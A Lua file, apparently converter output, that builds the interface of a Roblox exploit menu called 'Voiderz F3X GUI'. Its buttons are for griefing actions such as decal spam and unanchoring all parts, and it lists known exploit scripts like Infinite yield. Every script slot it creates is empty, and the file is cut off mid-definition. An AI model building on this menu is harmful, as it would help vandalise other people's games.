--[[
Archival porpuses only
]]--
--[=[
 d888b  db    db d888888b      .d888b.      db      db    db  .d8b.  
88' Y8b 88    88   `88'        VP  `8D      88      88    88 d8' `8b 
88      88    88    88            odD'      88      88    88 88ooo88 
88  ooo 88    88    88          .88'        88      88    88 88~~~88 
88. ~8~ 88b  d88   .88.        j88.         88booo. 88b  d88 88   88    @uniquadev
 Y888P  ~Y8888P' Y888888P      888888D      Y88888P ~Y8888P' YP   YP  CONVERTER 
]=]

-- Instances: 165 | Scripts: 58 | Modules: 0 | Tags: 0
local G2L = {};

-- StarterGui.ScreenGui
G2L["1"] = Instance.new("ScreenGui", game:GetService("Players").LocalPlayer:WaitForChild("PlayerGui"));
G2L["1"]["ResetOnSpawn"] = false;
G2L["1"]["ZIndexBehavior"] = Enum.ZIndexBehavior.Sibling;


-- StarterGui.ScreenGui.Frame
G2L["2"] = Instance.new("Frame", G2L["1"]);
G2L["2"]["BackgroundColor3"] = Color3.fromRGB(26, 0, 172);
G2L["2"]["BorderColor3"] = Color3.fromRGB(0, 0, 0);
G2L["2"]["BorderSizePixel"] = 2;
G2L["2"]["Position"] = UDim2.new(0.41691, 0, 0.24331, 0);
G2L["2"]["Size"] = UDim2.new(0, 392, 0, 403);


-- StarterGui.ScreenGui.Frame.UIGradient
G2L["3"] = Instance.new("UIGradient", G2L["2"]);
G2L["3"]["Color"] = ColorSequence.new{ColorSequenceKeypoint.new(0.000, Color3.fromRGB(255, 255, 255)), ColorSequenceKeypoint.new(1.000, Color3.fromRGB(44, 255, 142))};


-- StarterGui.ScreenGui.Frame.TextLabel
G2L["4"] = Instance.new("TextLabel", G2L["2"]);
G2L["4"]["BackgroundColor3"] = Color3.fromRGB(255, 255, 255);
G2L["4"]["BackgroundTransparency"] = 1;
G2L["4"]["BorderColor3"] = Color3.fromRGB(0, 0, 0);
G2L["4"]["BorderSizePixel"] = 0;
G2L["4"]["FontFace"] = Font.new([[rbxasset://fonts/families/Michroma.json]], Enum.FontWeight.Regular, Enum.FontStyle.Normal);
G2L["4"]["Size"] = UDim2.new(0, 392, 0, 44);
G2L["4"]["Text"] = [[Voiderz F3X GUI]];
G2L["4"]["TextColor3"] = Color3.fromRGB(0, 0, 0);
G2L["4"]["TextScaled"] = true;
G2L["4"]["TextSize"] = 14;
G2L["4"]["TextWrapped"] = true;


-- StarterGui.ScreenGui.Frame.localplayerbutton
G2L["5"] = Instance.new("TextButton", G2L["2"]);
G2L["5"]["BackgroundColor3"] = Color3.fromRGB(0, 81, 16);
G2L["5"]["BorderColor3"] = Color3.fromRGB(0, 0, 0);
G2L["5"]["BorderSizePixel"] = 0;
G2L["5"]["FontFace"] = Font.new([[rbxasset://fonts/families/Michroma.json]], Enum.FontWeight.Regular, Enum.FontStyle.Normal);
G2L["5"]["Name"] = [[localplayerbutton]];
G2L["5"]["Position"] = UDim2.new(0.72449, 0, 0.10918, 0);
G2L["5"]["RichText"] = true;
G2L["5"]["Size"] = UDim2.new(0, 108, 0, 50);
G2L["5"]["Text"] = [[Localplayer]];
G2L["5"]["TextColor3"] = Color3.fromRGB(0, 0, 0);
G2L["5"]["TextScaled"] = true;
G2L["5"]["TextSize"] = 14;
G2L["5"]["TextWrapped"] = true;


-- StarterGui.ScreenGui.Frame.localplayerbutton.UIGradient
G2L["6"] = Instance.new("UIGradient", G2L["5"]);
G2L["6"]["Color"] = ColorSequence.new{ColorSequenceKeypoint.new(0.000, Color3.fromRGB(255, 255, 255)), ColorSequenceKeypoint.new(1.000, Color3.fromRGB(44, 255, 142))};


-- StarterGui.ScreenGui.Frame.mainbutton
G2L["7"] = Instance.new("TextButton", G2L["2"]);
G2L["7"]["BackgroundColor3"] = Color3.fromRGB(0, 81, 16);
G2L["7"]["BorderColor3"] = Color3.fromRGB(0, 0, 0);
G2L["7"]["BorderSizePixel"] = 0;
G2L["7"]["FontFace"] = Font.new([[rbxasset://fonts/families/Michroma.json]], Enum.FontWeight.Regular, Enum.FontStyle.Normal);
G2L["7"]["Name"] = [[mainbutton]];
G2L["7"]["Position"] = UDim2.new(0.27296, 0, 0.10918, 0);
G2L["7"]["RichText"] = true;
G2L["7"]["Size"] = UDim2.new(0, 177, 0, 50);
G2L["7"]["Text"] = [[Main]];
G2L["7"]["TextColor3"] = Color3.fromRGB(0, 0, 0);
G2L["7"]["TextScaled"] = true;
G2L["7"]["TextSize"] = 14;
G2L["7"]["TextWrapped"] = true;


-- StarterGui.ScreenGui.Frame.mainbutton.UIGradient
G2L["8"] = Instance.new("UIGradient", G2L["7"]);
G2L["8"]["Color"] = ColorSequence.new{ColorSequenceKeypoint.new(0.000, Color3.fromRGB(255, 255, 255)), ColorSequenceKeypoint.new(1.000, Color3.fromRGB(44, 255, 142))};


-- StarterGui.ScreenGui.Frame.home
G2L["9"] = Instance.new("Frame", G2L["2"]);
G2L["9"]["BackgroundColor3"] = Color3.fromRGB(26, 0, 172);
G2L["9"]["BorderColor3"] = Color3.fromRGB(0, 0, 0);
G2L["9"]["BorderSizePixel"] = 0;
G2L["9"]["Name"] = [[home]];
G2L["9"]["Position"] = UDim2.new(0.00109, 0, 0.23573, 0);
G2L["9"]["Size"] = UDim2.new(0, 390, 0, 308);


-- StarterGui.ScreenGui.Frame.home.UIGradient
G2L["a"] = Instance.new("UIGradient", G2L["9"]);
G2L["a"]["Color"] = ColorSequence.new{ColorSequenceKeypoint.new(0.000, Color3.fromRGB(255, 255, 255)), ColorSequenceKeypoint.new(1.000, Color3.fromRGB(44, 255, 142))};


-- StarterGui.ScreenGui.Frame.home.TextLabel
G2L["b"] = Instance.new("TextLabel", G2L["9"]);
G2L["b"]["BackgroundColor3"] = Color3.fromRGB(255, 255, 255);
G2L["b"]["BackgroundTransparency"] = 1;
G2L["b"]["BorderColor3"] = Color3.fromRGB(0, 0, 0);
G2L["b"]["BorderSizePixel"] = 0;
G2L["b"]["FontFace"] = Font.new([[rbxasset://fonts/families/SourceSansPro.json]], Enum.FontWeight.Regular, Enum.FontStyle.Normal);
G2L["b"]["Size"] = UDim2.new(0, 220, 0, 102);
G2L["b"]["Text"] = [[Highly inspired and also some scripts were taken from r0adbl0cking V2]];
G2L["b"]["TextColor3"] = Color3.fromRGB(0, 0, 0);
G2L["b"]["TextScaled"] = true;
G2L["b"]["TextSize"] = 14;
G2L["b"]["TextWrapped"] = true;


-- StarterGui.ScreenGui.Frame.home.TextLabel
G2L["c"] = Instance.new("TextLabel", G2L["9"]);
G2L["c"]["BackgroundColor3"] = Color3.fromRGB(255, 255, 255);
G2L["c"]["BackgroundTransparency"] = 1;
G2L["c"]["BorderColor3"] = Color3.fromRGB(0, 0, 0);
G2L["c"]["BorderSizePixel"] = 0;
G2L["c"]["FontFace"] = Font.new([[rbxasset://fonts/families/SourceSansPro.json]], Enum.FontWeight.Regular, Enum.FontStyle.Normal);
G2L["c"]["Position"] = UDim2.new(0, 0, 0.20455, 0);
G2L["c"]["Size"] = UDim2.new(0, 220, 0, 102);
G2L["c"]["Text"] = [[made by VOIDERTHEDESTROYER]];
G2L["c"]["TextColor3"] = Color3.fromRGB(0, 0, 0);
G2L["c"]["TextScaled"] = true;
G2L["c"]["TextSize"] = 14;
G2L["c"]["TextWrapped"] = true;


-- StarterGui.ScreenGui.Frame.home.ImageLabel
G2L["d"] = Instance.new("ImageLabel", G2L["9"]);
G2L["d"]["BackgroundColor3"] = Color3.fromRGB(255, 255, 255);
G2L["d"]["BackgroundTransparency"] = 1;
G2L["d"]["BorderColor3"] = Color3.fromRGB(0, 0, 0);
G2L["d"]["BorderSizePixel"] = 0;
G2L["d"]["Image"] = [[rbxassetid://74695241693105]];
G2L["d"]["Position"] = UDim2.new(0.0102, 0, 0.50649, 0);
G2L["d"]["Size"] = UDim2.new(0, 151, 0, 153);


-- StarterGui.ScreenGui.Frame.home.TextLabel
G2L["e"] = Instance.new("TextLabel", G2L["9"]);
G2L["e"]["BackgroundColor3"] = Color3.fromRGB(255, 255, 255);
G2L["e"]["BackgroundTransparency"] = 1;
G2L["e"]["BorderColor3"] = Color3.fromRGB(0, 0, 0);
G2L["e"]["BorderSizePixel"] = 0;
G2L["e"]["FontFace"] = Font.new([[rbxasset://fonts/families/SourceSansPro.json]], Enum.FontWeight.Regular, Enum.FontStyle.Normal);
G2L["e"]["Position"] = UDim2.new(0.56122, 0, 0, 0);
G2L["e"]["Size"] = UDim2.new(0, 159, 0, 102);
G2L["e"]["Text"] = [[use ts at ur own risk and responsability]];
G2L["e"]["TextColor3"] = Color3.fromRGB(0, 0, 0);
G2L["e"]["TextScaled"] = true;
G2L["e"]["TextSize"] = 14;
G2L["e"]["TextWrapped"] = true;


-- StarterGui.ScreenGui.Frame.home.TextLabel
G2L["f"] = Instance.new("TextLabel", G2L["9"]);
G2L["f"]["BackgroundColor3"] = Color3.fromRGB(255, 255, 255);
G2L["f"]["BackgroundTransparency"] = 1;
G2L["f"]["BorderColor3"] = Color3.fromRGB(0, 0, 0);
G2L["f"]["BorderSizePixel"] = 0;
G2L["f"]["FontFace"] = Font.new([[rbxasset://fonts/families/SourceSansPro.json]], Enum.FontWeight.Regular, Enum.FontStyle.Normal);
G2L["f"]["Position"] = UDim2.new(0.56122, 0, 0.31169, 0);
G2L["f"]["Size"] = UDim2.new(0, 159, 0, 102);
G2L["f"]["Text"] = [[inspiration by:r04dblocks,1sword1 and NOTHING]];
G2L["f"]["TextColor3"] = Color3.fromRGB(0, 0, 0);
G2L["f"]["TextScaled"] = true;
G2L["f"]["TextSize"] = 14;
G2L["f"]["TextWrapped"] = true;


-- StarterGui.ScreenGui.Frame.homebutton
G2L["10"] = Instance.new("TextButton", G2L["2"]);
G2L["10"]["BackgroundColor3"] = Color3.fromRGB(0, 81, 16);
G2L["10"]["BorderColor3"] = Color3.fromRGB(0, 0, 0);
G2L["10"]["BorderSizePixel"] = 0;
G2L["10"]["FontFace"] = Font.new([[rbxasset://fonts/families/Michroma.json]], Enum.FontWeight.Regular, Enum.FontStyle.Normal);
G2L["10"]["Name"] = [[homebutton]];
G2L["10"]["Position"] = UDim2.new(0, 0, 0.10918, 0);
G2L["10"]["RichText"] = true;
G2L["10"]["Size"] = UDim2.new(0, 107, 0, 50);
G2L["10"]["Text"] = [[Home]];
G2L["10"]["TextColor3"] = Color3.fromRGB(0, 0, 0);
G2L["10"]["TextScaled"] = true;
G2L["10"]["TextSize"] = 14;
G2L["10"]["TextWrapped"] = true;


-- StarterGui.ScreenGui.Frame.homebutton.UIGradient
G2L["11"] = Instance.new("UIGradient", G2L["10"]);
G2L["11"]["Color"] = ColorSequence.new{ColorSequenceKeypoint.new(0.000, Color3.fromRGB(255, 255, 255)), ColorSequenceKeypoint.new(1.000, Color3.fromRGB(44, 255, 142))};


-- StarterGui.ScreenGui.Frame.main
G2L["12"] = Instance.new("Frame", G2L["2"]);
G2L["12"]["BackgroundColor3"] = Color3.fromRGB(26, 0, 172);
G2L["12"]["BorderColor3"] = Color3.fromRGB(0, 0, 0);
G2L["12"]["BorderSizePixel"] = 0;
G2L["12"]["Name"] = [[main]];
G2L["12"]["Position"] = UDim2.new(0.00109, 0, 0.23325, 0);
G2L["12"]["Size"] = UDim2.new(0, 390, 0, 308);
G2L["12"]["Visible"] = false;


-- StarterGui.ScreenGui.Frame.main.UIGradient
G2L["13"] = Instance.new("UIGradient", G2L["12"]);
G2L["13"]["Color"] = ColorSequence.new{ColorSequenceKeypoint.new(0.000, Color3.fromRGB(255, 255, 255)), ColorSequenceKeypoint.new(1.000, Color3.fromRGB(44, 255, 142))};


-- StarterGui.ScreenGui.Frame.main.TextBox
G2L["14"] = Instance.new("TextBox", G2L["12"]);
G2L["14"]["BackgroundColor3"] = Color3.fromRGB(255, 255, 255);
G2L["14"]["BorderColor3"] = Color3.fromRGB(0, 0, 0);
G2L["14"]["BorderSizePixel"] = 0;
G2L["14"]["ClearTextOnFocus"] = false;
G2L["14"]["FontFace"] = Font.new([[rbxasset://fonts/families/Michroma.json]], Enum.FontWeight.Regular, Enum.FontStyle.Normal);
G2L["14"]["Position"] = UDim2.new(0, 0, 0.27273, 0);
G2L["14"]["RichText"] = true;
G2L["14"]["Size"] = UDim2.new(0, 89, 0, 28);
G2L["14"]["Text"] = [[74695241693105]];
G2L["14"]["TextColor3"] = Color3.fromRGB(0, 0, 0);
G2L["14"]["TextScaled"] = true;
G2L["14"]["TextSize"] = 14;
G2L["14"]["TextWrapped"] = true;


-- StarterGui.ScreenGui.Frame.main.TextBox.UIGradient
G2L["15"] = Instance.new("UIGradient", G2L["14"]);
G2L["15"]["Color"] = ColorSequence.new{ColorSequenceKeypoint.new(0.000, Color3.fromRGB(35, 1, 172)), ColorSequenceKeypoint.new(1.000, Color3.fromRGB(172, 0, 3))};


-- StarterGui.ScreenGui.Frame.main.ImageLabel
G2L["16"] = Instance.new("ImageLabel", G2L["12"]);
G2L["16"]["BackgroundColor3"] = Color3.fromRGB(255, 255, 255);
G2L["16"]["BackgroundTransparency"] = 1;
G2L["16"]["BorderColor3"] = Color3.fromRGB(0, 0, 0);
G2L["16"]["BorderSizePixel"] = 0;
G2L["16"]["Image"] = [[rbxassetid://74695241693105]];
G2L["16"]["Size"] = UDim2.new(0, 89, 0, 84);


-- StarterGui.ScreenGui.Frame.main.ImageLabel.LocalScript
G2L["17"] = Instance.new("LocalScript", G2L["16"]);



-- StarterGui.ScreenGui.Frame.main.TextButton
G2L["18"] = Instance.new("TextButton", G2L["12"]);
G2L["18"]["BackgroundColor3"] = Color3.fromRGB(255, 255, 255);
G2L["18"]["BorderColor3"] = Color3.fromRGB(0, 0, 0);
G2L["18"]["BorderSizePixel"] = 0;
G2L["18"]["FontFace"] = Font.new([[rbxasset://fonts/families/Michroma.json]], Enum.FontWeight.Regular, Enum.FontStyle.Normal);
G2L["18"]["Position"] = UDim2.new(0.24235, 0, 0.02273, 0);
G2L["18"]["Size"] = UDim2.new(0, 80, 0, 30);
G2L["18"]["Text"] = [[Skybox]];
G2L["18"]["TextColor3"] = Color3.fromRGB(47, 255, 89);
G2L["18"]["TextScaled"] = true;
G2L["18"]["TextSize"] = 14;
G2L["18"]["TextWrapped"] = true;


-- StarterGui.ScreenGui.Frame.main.TextButton.UIGradient
G2L["19"] = Instance.new("UIGradient", G2L["18"]);
G2L["19"]["Color"] = ColorSequence.new{ColorSequenceKeypoint.new(0.000, Color3.fromRGB(35, 1, 172)), ColorSequenceKeypoint.new(1.000, Color3.fromRGB(172, 0, 3))};


-- StarterGui.ScreenGui.Frame.main.TextButton.LocalScript
G2L["1a"] = Instance.new("LocalScript", G2L["18"]);



-- StarterGui.ScreenGui.Frame.main.TextButton
G2L["1b"] = Instance.new("TextButton", G2L["12"]);
G2L["1b"]["BackgroundColor3"] = Color3.fromRGB(255, 255, 255);
G2L["1b"]["BorderColor3"] = Color3.fromRGB(0, 0, 0);
G2L["1b"]["BorderSizePixel"] = 0;
G2L["1b"]["FontFace"] = Font.new([[rbxasset://fonts/families/Michroma.json]], Enum.FontWeight.Regular, Enum.FontStyle.Normal);
G2L["1b"]["Position"] = UDim2.new(0.24235, 0, 0.15584, 0);
G2L["1b"]["Size"] = UDim2.new(0, 80, 0, 30);
G2L["1b"]["Text"] = [[Decal spam]];
G2L["1b"]["TextColor3"] = Color3.fromRGB(47, 255, 89);
G2L["1b"]["TextScaled"] = true;
G2L["1b"]["TextSize"] = 14;
G2L["1b"]["TextWrapped"] = true;


-- StarterGui.ScreenGui.Frame.main.TextButton.UIGradient
G2L["1c"] = Instance.new("UIGradient", G2L["1b"]);
G2L["1c"]["Color"] = ColorSequence.new{ColorSequenceKeypoint.new(0.000, Color3.fromRGB(35, 1, 172)), ColorSequenceKeypoint.new(1.000, Color3.fromRGB(172, 0, 3))};


-- StarterGui.ScreenGui.Frame.main.TextButton.LocalScript
G2L["1d"] = Instance.new("LocalScript", G2L["1b"]);



-- StarterGui.ScreenGui.Frame.main.TextButton
G2L["1e"] = Instance.new("TextButton", G2L["12"]);
G2L["1e"]["BackgroundColor3"] = Color3.fromRGB(255, 255, 255);
G2L["1e"]["BorderColor3"] = Color3.fromRGB(0, 0, 0);
G2L["1e"]["BorderSizePixel"] = 0;
G2L["1e"]["FontFace"] = Font.new([[rbxasset://fonts/families/Michroma.json]], Enum.FontWeight.Regular, Enum.FontStyle.Normal);
G2L["1e"]["Position"] = UDim2.new(0.46939, 0, 0.02273, 0);
G2L["1e"]["Size"] = UDim2.new(0, 80, 0, 30);
G2L["1e"]["Text"] = [[Particles]];
G2L["1e"]["TextColor3"] = Color3.fromRGB(47, 255, 89);
G2L["1e"]["TextScaled"] = true;
G2L["1e"]["TextSize"] = 14;
G2L["1e"]["TextWrapped"] = true;


-- StarterGui.ScreenGui.Frame.main.TextButton.UIGradient
G2L["1f"] = Instance.new("UIGradient", G2L["1e"]);
G2L["1f"]["Color"] = ColorSequence.new{ColorSequenceKeypoint.new(0.000, Color3.fromRGB(35, 1, 172)), ColorSequenceKeypoint.new(1.000, Color3.fromRGB(172, 0, 3))};


-- StarterGui.ScreenGui.Frame.main.TextButton.LocalScript
G2L["20"] = Instance.new("LocalScript", G2L["1e"]);



-- StarterGui.ScreenGui.Frame.main.TextButton
G2L["21"] = Instance.new("TextButton", G2L["12"]);
G2L["21"]["BackgroundColor3"] = Color3.fromRGB(255, 255, 255);
G2L["21"]["BorderColor3"] = Color3.fromRGB(0, 0, 0);
G2L["21"]["BorderSizePixel"] = 0;
G2L["21"]["FontFace"] = Font.new([[rbxasset://fonts/families/Michroma.json]], Enum.FontWeight.Regular, Enum.FontStyle.Normal);
G2L["21"]["Position"] = UDim2.new(0.46939, 0, 0.15584, 0);
G2L["21"]["Size"] = UDim2.new(0, 80, 0, 30);
G2L["21"]["Text"] = [[Particles(FORK)]];
G2L["21"]["TextColor3"] = Color3.fromRGB(47, 255, 89);
G2L["21"]["TextScaled"] = true;
G2L["21"]["TextSize"] = 14;
G2L["21"]["TextWrapped"] = true;


-- StarterGui.ScreenGui.Frame.main.TextButton.UIGradient
G2L["22"] = Instance.new("UIGradient", G2L["21"]);
G2L["22"]["Color"] = ColorSequence.new{ColorSequenceKeypoint.new(0.000, Color3.fromRGB(35, 1, 172)), ColorSequenceKeypoint.new(1.000, Color3.fromRGB(172, 0, 3))};


-- StarterGui.ScreenGui.Frame.main.TextButton.LocalScript
G2L["23"] = Instance.new("LocalScript", G2L["21"]);



-- StarterGui.ScreenGui.Frame.main.TextButton
G2L["24"] = Instance.new("TextButton", G2L["12"]);
G2L["24"]["BackgroundColor3"] = Color3.fromRGB(255, 255, 255);
G2L["24"]["BorderColor3"] = Color3.fromRGB(0, 0, 0);
G2L["24"]["BorderSizePixel"] = 0;
G2L["24"]["FontFace"] = Font.new([[rbxasset://fonts/families/Michroma.json]], Enum.FontWeight.Regular, Enum.FontStyle.Normal);
G2L["24"]["Position"] = UDim2.new(0.24235, 0, 0.27273, 0);
G2L["24"]["Size"] = UDim2.new(0, 80, 0, 30);
G2L["24"]["Text"] = [[Rotate parts]];
G2L["24"]["TextColor3"] = Color3.fromRGB(47, 255, 89);
G2L["24"]["TextScaled"] = true;
G2L["24"]["TextSize"] = 14;
G2L["24"]["TextWrapped"] = true;


-- StarterGui.ScreenGui.Frame.main.TextButton.UIGradient
G2L["25"] = Instance.new("UIGradient", G2L["24"]);
G2L["25"]["Color"] = ColorSequence.new{ColorSequenceKeypoint.new(0.000, Color3.fromRGB(35, 1, 172)), ColorSequenceKeypoint.new(1.000, Color3.fromRGB(172, 0, 3))};


-- StarterGui.ScreenGui.Frame.main.TextButton.LocalScript
G2L["26"] = Instance.new("LocalScript", G2L["24"]);



-- StarterGui.ScreenGui.Frame.main.TextButton
G2L["27"] = Instance.new("TextButton", G2L["12"]);
G2L["27"]["BackgroundColor3"] = Color3.fromRGB(255, 255, 255);
G2L["27"]["BorderColor3"] = Color3.fromRGB(0, 0, 0);
G2L["27"]["BorderSizePixel"] = 0;
G2L["27"]["FontFace"] = Font.new([[rbxasset://fonts/families/Michroma.json]], Enum.FontWeight.Regular, Enum.FontStyle.Normal);
G2L["27"]["Position"] = UDim2.new(0.46939, 0, 0.27273, 0);
G2L["27"]["Size"] = UDim2.new(0, 80, 0, 30);
G2L["27"]["Text"] = [[Unanchor all]];
G2L["27"]["TextColor3"] = Color3.fromRGB(47, 255, 89);
G2L["27"]["TextScaled"] = true;
G2L["27"]["TextSize"] = 14;
G2L["27"]["TextWrapped"] = true;


-- StarterGui.ScreenGui.Frame.main.TextButton.UIGradient
G2L["28"] = Instance.new("UIGradient", G2L["27"]);
G2L["28"]["Color"] = ColorSequence.new{ColorSequenceKeypoint.new(0.000, Color3.fromRGB(35, 1, 172)), ColorSequenceKeypoint.new(1.000, Color3.fromRGB(172, 0, 3))};


-- StarterGui.ScreenGui.Frame.main.TextButton.LocalScript
G2L["29"] = Instance.new("LocalScript", G2L["27"]);



-- StarterGui.ScreenGui.Frame.main.ScrollingFrame
G2L["2a"] = Instance.new("ScrollingFrame", G2L["12"]);
G2L["2a"]["Active"] = true;
G2L["2a"]["BackgroundColor3"] = Color3.fromRGB(255, 255, 255);
G2L["2a"]["BorderColor3"] = Color3.fromRGB(0, 0, 0);
G2L["2a"]["BorderSizePixel"] = 0;
G2L["2a"]["Position"] = UDim2.new(0.01786, 0, 0.3961, 0);
G2L["2a"]["ScrollBarImageColor3"] = Color3.fromRGB(0, 0, 0);
G2L["2a"]["Size"] = UDim2.new(0, 168, 0, 143);


-- StarterGui.ScreenGui.Frame.main.ScrollingFrame.UIGradient
G2L["2b"] = Instance.new("UIGradient", G2L["2a"]);
G2L["2b"]["Color"] = ColorSequence.new{ColorSequenceKeypoint.new(0.000, Color3.fromRGB(35, 1, 172)), ColorSequenceKeypoint.new(1.000, Color3.fromRGB(172, 0, 3))};


-- StarterGui.ScreenGui.Frame.main.ScrollingFrame.TextLabel
G2L["2c"] = Instance.new("TextLabel", G2L["2a"]);
G2L["2c"]["BackgroundColor3"] = Color3.fromRGB(255, 255, 255);
G2L["2c"]["BackgroundTransparency"] = 1;
G2L["2c"]["BorderColor3"] = Color3.fromRGB(0, 0, 0);
G2L["2c"]["BorderSizePixel"] = 0;
G2L["2c"]["FontFace"] = Font.new([[rbxasset://fonts/families/Michroma.json]], Enum.FontWeight.Regular, Enum.FontStyle.Normal);
G2L["2c"]["Size"] = UDim2.new(0, 153, 0, 50);
G2L["2c"]["Text"] = [[More scripts]];
G2L["2c"]["TextColor3"] = Color3.fromRGB(255, 255, 255);
G2L["2c"]["TextScaled"] = true;
G2L["2c"]["TextSize"] = 14;
G2L["2c"]["TextWrapped"] = true;


-- StarterGui.ScreenGui.Frame.main.ScrollingFrame.UIListLayout
G2L["2d"] = Instance.new("UIListLayout", G2L["2a"]);
G2L["2d"]["SortOrder"] = Enum.SortOrder.LayoutOrder;


-- StarterGui.ScreenGui.Frame.main.ScrollingFrame.TextButton
G2L["2e"] = Instance.new("TextButton", G2L["2a"]);
G2L["2e"]["BackgroundColor3"] = Color3.fromRGB(114, 31, 117);
G2L["2e"]["BackgroundTransparency"] = 0.5;
G2L["2e"]["BorderColor3"] = Color3.fromRGB(0, 0, 0);
G2L["2e"]["BorderSizePixel"] = 0;
G2L["2e"]["FontFace"] = Font.new([[rbxasset://fonts/families/Michroma.json]], Enum.FontWeight.Regular, Enum.FontStyle.Normal);
G2L["2e"]["Position"] = UDim2.new(0, 0, 0.08117, 0);
G2L["2e"]["Size"] = UDim2.new(0, 153, 0, 30);
G2L["2e"]["Text"] = [[R0adbl0ck1ng]];
G2L["2e"]["TextColor3"] = Color3.fromRGB(255, 255, 255);
G2L["2e"]["TextScaled"] = true;
G2L["2e"]["TextSize"] = 14;
G2L["2e"]["TextWrapped"] = true;


-- StarterGui.ScreenGui.Frame.main.ScrollingFrame.TextButton.LocalScript
G2L["2f"] = Instance.new("LocalScript", G2L["2e"]);



-- StarterGui.ScreenGui.Frame.main.ScrollingFrame.TextButton
G2L["30"] = Instance.new("TextButton", G2L["2a"]);
G2L["30"]["BackgroundColor3"] = Color3.fromRGB(114, 31, 117);
G2L["30"]["BackgroundTransparency"] = 0.5;
G2L["30"]["BorderColor3"] = Color3.fromRGB(0, 0, 0);
G2L["30"]["BorderSizePixel"] = 0;
G2L["30"]["FontFace"] = Font.new([[rbxasset://fonts/families/Michroma.json]], Enum.FontWeight.Regular, Enum.FontStyle.Normal);
G2L["30"]["Position"] = UDim2.new(0, 0, 0.12987, 0);
G2L["30"]["Size"] = UDim2.new(0, 153, 0, 30);
G2L["30"]["Text"] = [[Stummy guns by 15anz]];
G2L["30"]["TextColor3"] = Color3.fromRGB(255, 255, 255);
G2L["30"]["TextScaled"] = true;
G2L["30"]["TextSize"] = 14;
G2L["30"]["TextWrapped"] = true;


-- StarterGui.ScreenGui.Frame.main.ScrollingFrame.TextButton.LocalScript
G2L["31"] = Instance.new("LocalScript", G2L["30"]);



-- StarterGui.ScreenGui.Frame.main.ScrollingFrame.TextButton
G2L["32"] = Instance.new("TextButton", G2L["2a"]);
G2L["32"]["BackgroundColor3"] = Color3.fromRGB(114, 31, 117);
G2L["32"]["BackgroundTransparency"] = 0.5;
G2L["32"]["BorderColor3"] = Color3.fromRGB(0, 0, 0);
G2L["32"]["BorderSizePixel"] = 0;
G2L["32"]["FontFace"] = Font.new([[rbxasset://fonts/families/Michroma.json]], Enum.FontWeight.Regular, Enum.FontStyle.Normal);
G2L["32"]["Position"] = UDim2.new(0, 0, 0.17857, 0);
G2L["32"]["Size"] = UDim2.new(0, 153, 0, 30);
G2L["32"]["Text"] = [[Raining trolls]];
G2L["32"]["TextColor3"] = Color3.fromRGB(255, 255, 255);
G2L["32"]["TextScaled"] = true;
G2L["32"]["TextSize"] = 14;
G2L["32"]["TextWrapped"] = true;


-- StarterGui.ScreenGui.Frame.main.ScrollingFrame.TextButton.LocalScript
G2L["33"] = Instance.new("LocalScript", G2L["32"]);



-- StarterGui.ScreenGui.Frame.main.ScrollingFrame.TextButton
G2L["34"] = Instance.new("TextButton", G2L["2a"]);
G2L["34"]["BackgroundColor3"] = Color3.fromRGB(114, 31, 117);
G2L["34"]["BackgroundTransparency"] = 0.5;
G2L["34"]["BorderColor3"] = Color3.fromRGB(0, 0, 0);
G2L["34"]["BorderSizePixel"] = 0;
G2L["34"]["FontFace"] = Font.new([[rbxasset://fonts/families/Michroma.json]], Enum.FontWeight.Regular, Enum.FontStyle.Normal);
G2L["34"]["Position"] = UDim2.new(0, 0, 0.22727, 0);
G2L["34"]["RichText"] = true;
G2L["34"]["Size"] = UDim2.new(0, 153, 0, 30);
G2L["34"]["Text"] = [[C00lgui F3X]];
G2L["34"]["TextColor3"] = Color3.fromRGB(255, 255, 255);
G2L["34"]["TextScaled"] = true;
G2L["34"]["TextSize"] = 14;
G2L["34"]["TextWrapped"] = true;


-- StarterGui.ScreenGui.Frame.main.ScrollingFrame.TextButton.LocalScript
G2L["35"] = Instance.new("LocalScript", G2L["34"]);



-- StarterGui.ScreenGui.Frame.main.ScrollingFrame.TextButton
G2L["36"] = Instance.new("TextButton", G2L["2a"]);
G2L["36"]["BackgroundColor3"] = Color3.fromRGB(114, 31, 117);
G2L["36"]["BackgroundTransparency"] = 0.5;
G2L["36"]["BorderColor3"] = Color3.fromRGB(0, 0, 0);
G2L["36"]["BorderSizePixel"] = 0;
G2L["36"]["FontFace"] = Font.new([[rbxasset://fonts/families/Michroma.json]], Enum.FontWeight.Regular, Enum.FontStyle.Normal);
G2L["36"]["Position"] = UDim2.new(0, 0, 0.27597, 0);
G2L["36"]["RichText"] = true;
G2L["36"]["Size"] = UDim2.new(0, 153, 0, 30);
G2L["36"]["Text"] = [[My last GUI(not last but okay)]];
G2L["36"]["TextColor3"] = Color3.fromRGB(255, 255, 255);
G2L["36"]["TextScaled"] = true;
G2L["36"]["TextSize"] = 14;
G2L["36"]["TextWrapped"] = true;


-- StarterGui.ScreenGui.Frame.main.ScrollingFrame.TextButton.LocalScript
G2L["37"] = Instance.new("LocalScript", G2L["36"]);



-- StarterGui.ScreenGui.Frame.main.ScrollingFrame.TextButton
G2L["38"] = Instance.new("TextButton", G2L["2a"]);
G2L["38"]["BackgroundColor3"] = Color3.fromRGB(114, 31, 117);
G2L["38"]["BackgroundTransparency"] = 0.5;
G2L["38"]["BorderColor3"] = Color3.fromRGB(0, 0, 0);
G2L["38"]["BorderSizePixel"] = 0;
G2L["38"]["FontFace"] = Font.new([[rbxasset://fonts/families/Michroma.json]], Enum.FontWeight.Regular, Enum.FontStyle.Normal);
G2L["38"]["Position"] = UDim2.new(0, 0, 0.32468, 0);
G2L["38"]["RichText"] = true;
G2L["38"]["Size"] = UDim2.new(0, 153, 0, 30);
G2L["38"]["Text"] = [[Infinite yield]];
G2L["38"]["TextColor3"] = Color3.fromRGB(255, 255, 255);
G2L["38"]["TextScaled"] = true;
G2L["38"]["TextSize"] = 14;
G2L["38"]["TextWrapped"] = true;


-- StarterGui.ScreenGui.Frame.main.ScrollingFrame.TextButton.LocalScript
G2L["39"] = Instance.new("LocalScript", G2L["38"]);



-- StarterGui.ScreenGui.Frame.main.ScrollingFrame.TextButton
G2L["3a"] = Instance.new("TextButton", G2L["2a"]);
G2L["3a"]["BackgroundColor3"] = Color3.fromRGB(114, 31, 117);
G2L["3a"]["BackgroundTransparency"] = 0.5;
G2L["3a"]["BorderColor3"] = Color3.fromRGB(0, 0, 0);
G2L["3a"]["BorderSizePixel"] = 0;
G2L["3a"]["FontFace"] = Font.new([[rbxasset://fonts/families/Michroma.json]], Enum.FontWeight.Regular, Enum.FontStyle.Normal);
G2L["3a"]["Position"] = UDim2.new(0, 0, 0.32468, 0);
G2L["3a"]["RichText"] = true;
